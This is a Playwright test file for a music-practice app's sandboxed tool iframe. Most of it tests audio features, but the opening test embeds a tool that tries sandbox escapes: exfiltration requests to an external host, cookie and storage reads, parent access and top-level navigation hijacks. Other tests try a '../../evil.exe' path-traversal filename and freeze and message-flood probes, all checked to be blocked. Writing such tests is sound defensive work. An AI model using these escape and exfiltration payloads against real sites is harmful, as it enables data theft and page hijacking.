import { expect, test, type Page } from "@playwright/test";
import {
  consolePanel,
  openCode,
  runTool,
  status,
  toolFile,
  toolFrame,
} from "../helpers";
import { APP_ORIGIN, APP_PORT, SANDBOX_ORIGIN } from "../origins";

// Every way out of the sandbox we can think of. Each attempt records "blocked" or "ALLOWED: …".
const ESCAPE_ATTEMPTS = String.raw`
<pre id="out"></pre>
<script>
  const results = {};
  const out = document.getElementById("out");
  async function attempt(name, fn) {
    try {
      const value = await Promise.race([fn(), new Promise((_, reject) => setTimeout(() => reject(new Error("timeout")), 2000))]);
      results[name] = "ALLOWED: " + String(value).slice(0, 60);
    } catch (error) {
      results[name] = "blocked";
    }
    out.textContent = JSON.stringify(results);
  }
  (async () => {
    await attempt("fetch-app", () => fetch("${APP_ORIGIN}/").then((r) => r.status));
    await attempt("fetch-sandbox", () => fetch("${SANDBOX_ORIGIN}/run.html").then((r) => r.status));
    await attempt("fetch-sandbox-escape", () => fetch("${SANDBOX_ORIGIN}/sounds/../run.html").then((r) => r.status));
    await attempt("samples", () => fetch("${SANDBOX_ORIGIN}/sounds/ms-basic/manifest.json").then((r) => r.status));
    await attempt("fetch-external", () => fetch("https://example.com/?exfil=1").then((r) => r.status));
    await attempt("xhr", () => new Promise((resolve, reject) => {
      const xhr = new XMLHttpRequest();
      xhr.open("GET", "${APP_ORIGIN}/?exfil=xhr");
      xhr.onload = () => resolve(xhr.status);
      xhr.onerror = () => reject(new Error("xhr"));
      xhr.send();
    }));
    await attempt("websocket", () => new Promise((resolve, reject) => {
      const socket = new WebSocket("ws://localhost:${APP_PORT}/");
      socket.onopen = () => resolve("open");
      socket.onerror = () => reject(new Error("ws"));
    }));
    await attempt("image", () => new Promise((resolve, reject) => {
      const image = new Image();
      image.onload = () => resolve("loaded");
      image.onerror = () => reject(new Error("img"));
      image.src = "${APP_ORIGIN}/favicon.ico?exfil=img";
    }));
    await attempt("cookie", () => document.cookie);
    await attempt("localStorage", () => localStorage.length);
    await attempt("indexedDB", () => new Promise((resolve, reject) => {
      const request = indexedDB.open("x");
      request.onsuccess = () => resolve("opened");
      request.onerror = () => reject(new Error("idb"));
    }));
    await attempt("parent-dom", () => window.parent.document.title);
    await attempt("top-url", () => window.top.location.href);
    await attempt("top-navigation", () => { window.top.location.href = "${APP_ORIGIN}/?hijacked"; return "navigated"; });
    await attempt("popup", () => { const win = window.open("${APP_ORIGIN}/?popup"); if (!win) throw new Error("null"); return "opened"; });
    await attempt("webrtc", () => new RTCPeerConnection());
    await attempt("save-too-big", () => lab.save("x".repeat(200000)));
    await attempt("storage", () => lab.save({ ok: true }).then(() => lab.load()).then((value) => JSON.stringify(value)));
    out.dataset.done = "true";
  })();
</script>`;

test("blocks network, storage, parent access, navigation and popups", async ({
  page,
  context,
}) => {
  const leaked: string[] = [];
  page.on("requestfinished", (request) => {
    if (/exfil|hijacked|popup/.test(request.url())) leaked.push(request.url());
  });
  const popups: string[] = [];
  context.on("page", (popup) => popups.push(popup.url()));

  await runTool(page, toolFile("escape-attempts", ESCAPE_ATTEMPTS));
  const out = toolFrame(page).locator("#out");
  await expect(out).toHaveAttribute("data-done", "true", { timeout: 20_000 });
  const results = JSON.parse((await out.textContent()) ?? "{}") as Record<
    string,
    string
  >;

  // The two allowed channels: the tool's own storage and the SDK's sample library.
  const { storage, samples, ...escapes } = results;
  expect(storage).toBe('ALLOWED: {"ok":true}');
  expect(samples).toBe("ALLOWED: 200");
  for (const [name, result] of Object.entries(escapes))
    expect(result, name).toBe("blocked");
  expect(Object.keys(escapes)).toHaveLength(16);

  // The tool could not navigate the app: we are still on its workshop page.
  expect(page.url()).toBe(`${APP_ORIGIN}/t/escape-attempts/edit`);
  expect(leaked).toEqual([]);
  expect(popups).toEqual([]);
  await openCode(page);
  await expect(consolePanel(page)).toContainText(
    "Blocked by the sandbox (connect-src)",
  );
});

test("loads sampled instruments and drums from the sandbox's sound library", async ({
  page,
}) => {
  await runTool(
    page,
    toolFile(
      "samples",
      `
    <output id="result">loading</output>
    <script>
      (async () => {
        await lab.sound.load("piano", "cello", "drums");
        lab.sound.note("C4", "8n", undefined, { instrument: "cello" });
        lab.sound.drum("snare");
        lab.sound.click(undefined, { sound: "woodblock", accent: true });
        document.getElementById("result").textContent = ["piano", "cello", "drums", "keys"].map((n) => n + ":" + lab.sound.isLoaded(n)).join(" ");
      })().catch((e) => { document.getElementById("result").textContent = "failed: " + e.message; });
    </script>`,
    ),
  );
  await expect(toolFrame(page).locator("#result")).toHaveText(
    "piano:true cello:true drums:true keys:true",
    { timeout: 15_000 },
  );
  await openCode(page);
  await expect(consolePanel(page).locator("li.error, li.warn")).toHaveCount(0);
});

test("lab.sound glides a note's pitch (sampled and synth) and plays a dead note as a short scratch", async ({
  page,
}) => {
  await runTool(
    page,
    toolFile(
      "glide",
      `
    <output id="result">rendering</output>
    <script>
      // Mono samples of a 16-bit stereo WAV (44-byte header), left channel.
      const samples = (wav) => { const view = new DataView(wav.buffer, wav.byteOffset); const out = []; for (let i = 44; i + 1 < wav.length; i += 4) out.push(view.getInt16(i, true) / 32768); return out; };
      // Pitch between two times by autocorrelation (60–1000 Hz): the shortest lag that repeats almost
      // as well as the best one, so a sampled piano's overtones don't fool it.
      const rate = (data, from, to) => {
        const a = Math.round(from * 44100), b = Math.round(to * 44100), corr = [];
        for (let lag = 44; lag <= 735; lag++) { let sum = 0; for (let i = a; i + lag < b; i++) sum += data[i] * data[i + lag]; corr[lag] = sum / (b - a - lag); }
        const best = Math.max(...corr.slice(44));
        for (let lag = 45; lag < 735; lag++) if (corr[lag] >= 0.9 * best && corr[lag] >= corr[lag - 1] && corr[lag] >= corr[lag + 1]) return 44100 / lag;
        return 0;
      };
      const level = (data, from, to) => { let peak = 0; for (let i = Math.round(from * 44100); i < to * 44100; i++) peak = Math.max(peak, Math.abs(data[i])); return peak; };
      (async () => {
        await lab.sound.load("piano");
        const out = [];
        for (const instrument of ["keys", "piano"]) {
          const wav = await lab.render.wav({ seconds: 1.2, instruments: [instrument] }, (sound) => {
            sound.note("C3", 1, 0, { instrument, glide: { to: "C4", after: 0.3, over: 0.1 } });
          });
          const data = samples(wav);
          out.push(instrument + ":" + (rate(data, 0.6, 0.9) / rate(data, 0.05, 0.25)).toFixed(1));
        }
        const dead = samples(await lab.render.wav({ seconds: 0.6 }, (sound) => sound.note("E2", "2n", 0, { instrument: "keys", muted: true })));
        out.push("dead:" + (level(dead, 0, 0.05) > 0.01) + "," + (level(dead, 0.25, 0.6) < 0.01));
        document.getElementById("result").textContent = out.join(" ");
      })().catch((e) => { document.getElementById("result").textContent = "failed: " + e.message; });
    </script>`,
    ),
  );
  const result = toolFrame(page).locator("#result");
  await expect(result).not.toHaveText("rendering", { timeout: 20_000 });
  const [keys, piano, dead] = (await result.textContent())!.split(" ");
  // An octave up doubles the pitch.
  for (const [name, ratio] of [keys, piano].map((item) => item!.split(":"))) {
    expect(Number(ratio), `${name} glides an octave`).toBeGreaterThan(1.6);
    expect(Number(ratio), `${name} glides an octave`).toBeLessThan(2.5);
  }
  expect(dead).toBe("dead:true,true");
  await openCode(page);
  await expect(consolePanel(page).locator("li.error")).toHaveCount(0);
});

test("lab.render.wav keeps sounds that end early: a cut open hi-hat and finished slides; live playback still frees them", async ({
  page,
}) => {
  await runTool(
    page,
    toolFile(
      "render-cut",
      `
    <output id="result">rendering</output>
    <script>
      // The left channel's loudest sample between two times of a 16-bit stereo WAV (44-byte header).
      const peak = (wav, from, to) => { const view = new DataView(wav.buffer, wav.byteOffset); let most = 0; for (let i = Math.round(from * 44100); i < to * 44100; i++) most = Math.max(most, Math.abs(view.getInt16(44 + i * 4, true)) / 32768); return most; };
      // Count the sample players let go of, for the live part.
      let freed = 0;
      const disconnect = AudioNode.prototype.disconnect;
      AudioNode.prototype.disconnect = function (...args) { if (this instanceof AudioBufferSourceNode) freed++; return disconnect.apply(this, args); };
      (async () => {
        await lab.sound.load("piano", "drums");
        // Everything ends well before the file does, which is when the sounds used to be lost.
        const wav = await lab.render.wav({ seconds: 6, instruments: ["piano", "drums"] }, (sound) => {
          sound.drum("openhat", 0);
          sound.drum("hat", 0.6);
          sound.note("C4", "8n", 1.5, { instrument: "piano", glide: { to: "C5" } });
          sound.note("C4", "8n", 3.5, { instrument: "keys", glide: { to: "C5" } });
        });
        const heard = [["openhat", 0.05, 0.5], ["piano", 1.55, 1.75], ["keys", 3.55, 3.75]].map(([name, from, to]) => name + ":" + (peak(wav, from, to) > 0.005));
        const before = freed;
        lab.sound.drum("openhat");
        lab.sound.drum("hat", "+0.2");
        lab.sound.note("C4", "8n", undefined, { instrument: "piano", glide: { to: "C5" } });
        for (let i = 0; i < 50 && freed - before < 2; i++) await new Promise((r) => setTimeout(r, 100));
        document.getElementById("result").textContent = heard.join(" ") + " live-freed:" + (freed - before >= 2);
      })().catch((e) => { document.getElementById("result").textContent = "failed: " + e.message; });
    </script>`,
    ),
  );
  await expect(toolFrame(page).locator("#result")).toHaveText(
    "openhat:true piano:true keys:true live-freed:true",
    { timeout: 20_000 },
  );
});

test("kills a tool that navigates its own frame", async ({ page }) => {
  await runTool(
    page,
    toolFile(
      "self-navigation",
      `<script>setTimeout(() => { location.href = "${APP_ORIGIN}/?escaped"; }, 300);</script>`,
    ),
    "navigated",
  );
  await expect(page.getByRole("alert")).toContainText(
    "tried to leave the sandbox",
  );
  await expect(page.locator('iframe[data-testid="tool-iframe"]')).toHaveCount(
    0,
  );
});

test("kills a frozen tool while the app stays responsive", async ({ page }) => {
  await runTool(
    page,
    toolFile(
      "infinite-loop",
      `<p>About to freeze</p><script>setTimeout(() => { while (true) {} }, 300);</script>`,
    ),
  );
  await expect(status(page)).toHaveText("unresponsive", { timeout: 10_000 });
  await expect(page.getByRole("alert")).toContainText("stopped responding");

  // The app itself was never blocked: it still reacts immediately.
  const toggle = page.getByRole("button", { name: /theme/i });
  const before = await toggle.textContent();
  await toggle.click();
  await expect(toggle).not.toHaveText(before ?? "");

  // A fresh tool runs again once the frozen one is gone.
  await expect(
    page.getByRole("button", { name: "Restart tool" }),
  ).toBeVisible();
  // The browser may need a moment to tear down the frozen process; allow the app's boot timeout.
  await page
    .getByTestId("source")
    .fill(toolFile("healthy", `<p id="ok">fine</p>`));
  await page.getByTestId("run").click();
  await expect(status(page)).toHaveText("running", { timeout: 15_000 });
  await expect(toolFrame(page).locator("#ok")).toHaveText("fine");
});

test("forwards errors, console output and dialog notices", async ({ page }) => {
  await runTool(
    page,
    toolFile(
      "noisy",
      `
    <script>
      console.log("hello from the tool", { bars: 4 });
      alert("hi");
      window.parent.postMessage({ type: "evil", payload: 1 }, "*");
      Promise.reject(new Error("async oops"));
      lab.clock.nope();
    </script>`,
    ),
  );
  await openCode(page);
  const panel = consolePanel(page);
  await expect(panel).toContainText('hello from the tool {"bars":4}');
  await expect(panel).toContainText("alert() is not available in tools");
  await expect(panel).toContainText("lab.clock.nope is not a function");
  await expect(panel).toContainText(
    "Unhandled promise rejection: Error: async oops",
  );
  await expect(panel).toContainText(
    "Ignored a malformed message from the tool",
  );
});

test("ignores a flood of messages past the overall budget", async ({
  page,
}) => {
  await runTool(
    page,
    toolFile(
      "flood",
      `
    <p id="ok">still here</p>
    <script>
      for (let i = 0; i < 2000; i++) window.parent.postMessage({ type: "junk", i }, "*");
    </script>`,
    ),
  );
  await openCode(page);
  await expect(consolePanel(page)).toContainText("extra ones are ignored");
  await expect(toolFrame(page).locator("#ok")).toHaveText("still here");
});

test("saving a file needs the export permission, an allowed type and the musician's yes", async ({
  page,
}) => {
  // Raw requests, as a tool could post them past the SDK; the tool reads the app's answers itself.
  const probe = (permissions: string[]) =>
    toolFile(
      `export-${permissions.length}`,
      `
    <pre id="out"></pre>
    <script>
      const answers = {};
      window.addEventListener("message", (event) => {
        if (event.data?.type === "response" && event.data.id >= 9000) {
          answers[event.data.id] = event.data.ok ? JSON.stringify(event.data.result) : event.data.error;
          document.getElementById("out").textContent = JSON.stringify(answers);
        }
      });
      const ask = (id, params) => window.parent.postMessage({ type: "request", id, method: "file.export", params }, "*");
      window.ask = ask;
      ask(9001, { name: "a", type: "exe", data: "MZ" });
      ask(9002, { name: "a", type: "midi", data: "MThd" });
      lab.export({ name: "a", type: "txt", data: "hi" }).catch((error) => { answers.sdk = error.message; document.getElementById("out").textContent = JSON.stringify(answers); });
    </script>`,
      { permissions },
    );

  await runTool(page, probe([]));
  const out = toolFrame(page).locator("#out");
  await expect(out).toContainText(
    '9001":"This tool needs \\"export\\" in its manifest permissions',
  );
  await expect(out).toContainText('"sdk":"This tool needs \\"export\\"');

  await runTool(page, probe(["export"]));
  await expect(out).toContainText('can\'t save \\"exe\\" files');
  await expect(out).toContainText("must be bytes");
  // The SDK's own request reaches the app's dialog, with the type's extension added.
  const dialog = page.getByTestId("confirm-dialog");
  await expect(dialog.getByRole("heading")).toHaveText("Save a.txt?");
  await expect(dialog).toContainText(
    "wants to save a text file (2 bytes) to your device",
  );
  // One question at a time: a second request while it's open is refused.
  await toolFrame(page)
    .locator("#out")
    .evaluate(() =>
      (window as unknown as { ask: (id: number, params: unknown) => void }).ask(
        9003,
        { name: "../../evil.exe", type: "txt", data: "x" },
      ),
    );
  await expect(out).toContainText("Already asking to save a file");
  await page.getByTestId("confirm-cancel").click();
  await expect(dialog).toHaveCount(0);
  // After the pause that follows a Cancel, a folder in the name is removed.
  await page.waitForTimeout(2_100);
  await toolFrame(page)
    .locator("#out")
    .evaluate(() =>
      (window as unknown as { ask: (id: number, params: unknown) => void }).ask(
        9004,
        { name: "../../evil.exe", type: "txt", data: "x" },
      ),
    );
  await expect(dialog.getByRole("heading")).toHaveText("Save evil.exe.txt?");
  const download = page.waitForEvent("download");
  await page.getByTestId("confirm-ok").click();
  expect((await download).suggestedFilename()).toBe("evil.exe.txt");
  await expect(out).toContainText(
    '9004":"{\\"saved\\":true,\\"name\\":\\"evil.exe.txt\\"}',
  );
});

test("a press in a tool that isn't a built-in template still gets the app's Save question", async ({
  page,
}) => {
  // One press does it only in the app's own templates (ToolFrame's onePress): the press check says a
  // press happened in the tool, not which button it was, so a run, community or AI-built tool asks.
  await runTool(
    page,
    toolFile(
      "export-press",
      `
    <button id="save">Save</button>
    <script>
      document.getElementById("save").addEventListener("click", () => {
        lab.export({ name: "press", type: "txt", data: "hi" });
      });
    </script>`,
      { permissions: ["export"] },
    ),
  );
  let downloaded = false;
  page.on("download", () => (downloaded = true));
  await toolFrame(page).locator("#save").click();
  const dialog = page.getByTestId("confirm-dialog");
  await expect(dialog.getByRole("heading")).toHaveText("Save press.txt?");
  expect(downloaded).toBe(false);
  await page.getByTestId("confirm-cancel").click();
  await expect(dialog).toHaveCount(0);
  expect(downloaded).toBe(false);
});

test("persists saved progress between runs", async ({ page }) => {
  const counter = toolFile(
    "counter",
    `
    <output id="n"></output>
    <script>
      lab.load().then(async (saved) => {
        const n = (saved?.n ?? 0) + 1;
        await lab.save({ n });
        document.getElementById("n").textContent = String(n);
      });
    </script>`,
  );
  await page.goto("/");
  await page.evaluate(() =>
    localStorage.removeItem("practice-lab:progress:counter"),
  );
  await runTool(page, counter);
  await expect(toolFrame(page).locator("#n")).toHaveText("1");
  await page.getByRole("button", { name: "Restart", exact: true }).click();
  await expect(toolFrame(page).locator("#n")).toHaveText("2");
});

test("shows manifest errors instead of running", async ({ page }) => {
  await page.goto("/new?code");
  await openCode(page);
  await page
    .getByTestId("source")
    .fill(
      '<script type="application/lab-manifest">{"id":"x"}</script><p>hi</p>',
    );
  await page.getByTestId("run").click();
  await expect(page.getByRole("alert")).toContainText("Invalid manifest");
});

test("the SDK's charts, walking band, tuning, pitch analysis and drift work inside a tool", async ({
  page,
}) => {
  await runTool(
    page,
    toolFile(
      "sdk-expansion",
      `
    <output id="result">working</output>
    <lab-staff id="tenor" notes="C4 D4" clef="tenor"></lab-staff>
    <lab-tuner id="tuner" names="solfege" transpose="Bb"></lab-tuner>
    <script>
      (async () => {
        const out = [];
        const chart = lab.charts.parse("[A] |: Dm7 | G7 :| C / / A7 |");
        out.push("bars:" + chart.bars.length, "at:" + chart.chordAt(4, 3), "section:" + chart.sections[0].name);
        const trumpet = lab.score.pitch(261.63, { transpose: "Bb", names: "solfege" });
        out.push("written:" + trumpet.name);
        out.push("just:" + lab.score.cents(lab.tuning.frequency(64), 64, { temperament: "just" }));
        out.push("steady:" + lab.analysis.stability([0, 0.1, 0.2, 0.3].map((time) => ({ time, pitch: 69.05 }))).offsetCents);
        const beats = [0, 0.5, 1, 1.5].map((time, i) => ({ time, silent: i > 0 }));
        out.push("drift:" + lab.score.drift(beats, [0, 0.49, 0.97, 1.44]).tendency);
        const band = lab.band({ chart, bass: "walking", groove: "shuffle", comping: "shuffle" });
        let heard = 0;
        lab.clock.onBeat(() => { heard += 1; if (heard === 3) { lab.clock.stop(); band.remove(); out.push("band:" + band.chordAt(0) + "," + band.options.bass); document.getElementById("result").textContent = out.join(" "); } });
        lab.clock.bpm = 240;
        await lab.clock.start();
      })().catch((e) => { document.getElementById("result").textContent = "failed: " + e.message; });
    </script>`,
      { permissions: ["microphone"] },
    ),
  );
  const frame = toolFrame(page);
  await expect(frame.locator("#result")).toHaveText(
    "bars:5 at:A7 section:A written:Re4 just:14 steady:5 drift:rushing band:Dm7,walking",
    { timeout: 15_000 },
  );
  await expect(frame.locator("#tenor svg")).toBeVisible();
  await openCode(page);
  await expect(consolePanel(page).locator("li.error")).toHaveCount(0);
});

/** The share of a box's pixels on screen that are near white (each channel 240 or more), read from a screenshot. */
async function whiteShare(
  page: Page,
  box: { x: number; y: number; width: number; height: number },
) {
  const png = (await page.screenshot({ clip: box })).toString("base64");
  return page.evaluate(async (data) => {
    const image = new Image();
    image.src = `data:image/png;base64,${data}`;
    await image.decode();
    const canvas = document.createElement("canvas");
    canvas.width = image.width;
    canvas.height = image.height;
    const context = canvas.getContext("2d")!;
    context.drawImage(image, 0, 0);
    const { data: pixels } = context.getImageData(
      0,
      0,
      image.width,
      image.height,
    );
    let white = 0;
    for (let i = 0; i < pixels.length; i += 4)
      if (pixels[i]! >= 240 && pixels[i + 1]! >= 240 && pixels[i + 2]! >= 240)
        white += 1;
    return white / (pixels.length / 4);
  }, png);
}

for (const scheme of ["light", "dark"] as const)
  test(`a slow sandbox shows the tool's title, never a blank or white box (${scheme})`, async ({
    page,
  }) => {
    await page.emulateMedia({ colorScheme: scheme });
    // A slow network: the sandbox's page arrives (empty, with no colour scheme of its own) but its code is held
    // back until the checks below are done (8 seconds at most). That is when a frame shows white or blank.
    let release = () => {};
    const held = new Promise<void>((resolve) => (release = resolve));
    await page.route(`${SANDBOX_ORIGIN}/assets/**`, async (route) => {
      await Promise.race([held, page.waitForTimeout(8_000)]);
      await route.continue();
    });
    await page.goto("/templates/standard-metronome");
    const iframe = page.getByTestId("tool-iframe");
    const placeholder = page.getByTestId("tool-placeholder");
    await expect(placeholder).toBeVisible();
    const title = (await iframe.getAttribute("title"))!;
    await expect(placeholder).toHaveAttribute("data-title", title);
    // The name is drawn by CSS, from data-title.
    expect(
      await placeholder.evaluate(
        (element) => getComputedStyle(element, "::before").content,
      ),
    ).toBe(JSON.stringify(title));
    // The placeholder covers the whole frame, in the page's colours.
    const box = (await iframe.boundingBox())!;
    expect(await placeholder.boundingBox()).toEqual(box);
    const surface = await page.evaluate(() =>
      getComputedStyle(document.documentElement)
        .getPropertyValue("--surface")
        .trim(),
    );
    expect(surface).toBe(scheme === "dark" ? "#1a1d23" : "#ffffff");
    if (scheme === "dark") expect(await whiteShare(page, box)).toBe(0);
    release();
    // Once the tool has loaded, the placeholder goes and the tool is there, in the same box.
    await expect(placeholder).toHaveCount(0, { timeout: 15_000 });
    // Where the tool starts doesn't move (its height then follows the tool, as before).
    const after = (await iframe.boundingBox())!;
    expect([after.x, after.y, after.width]).toEqual([box.x, box.y, box.width]);
    await expect(toolFrame(page).getByRole("button").first()).toBeVisible();
  });
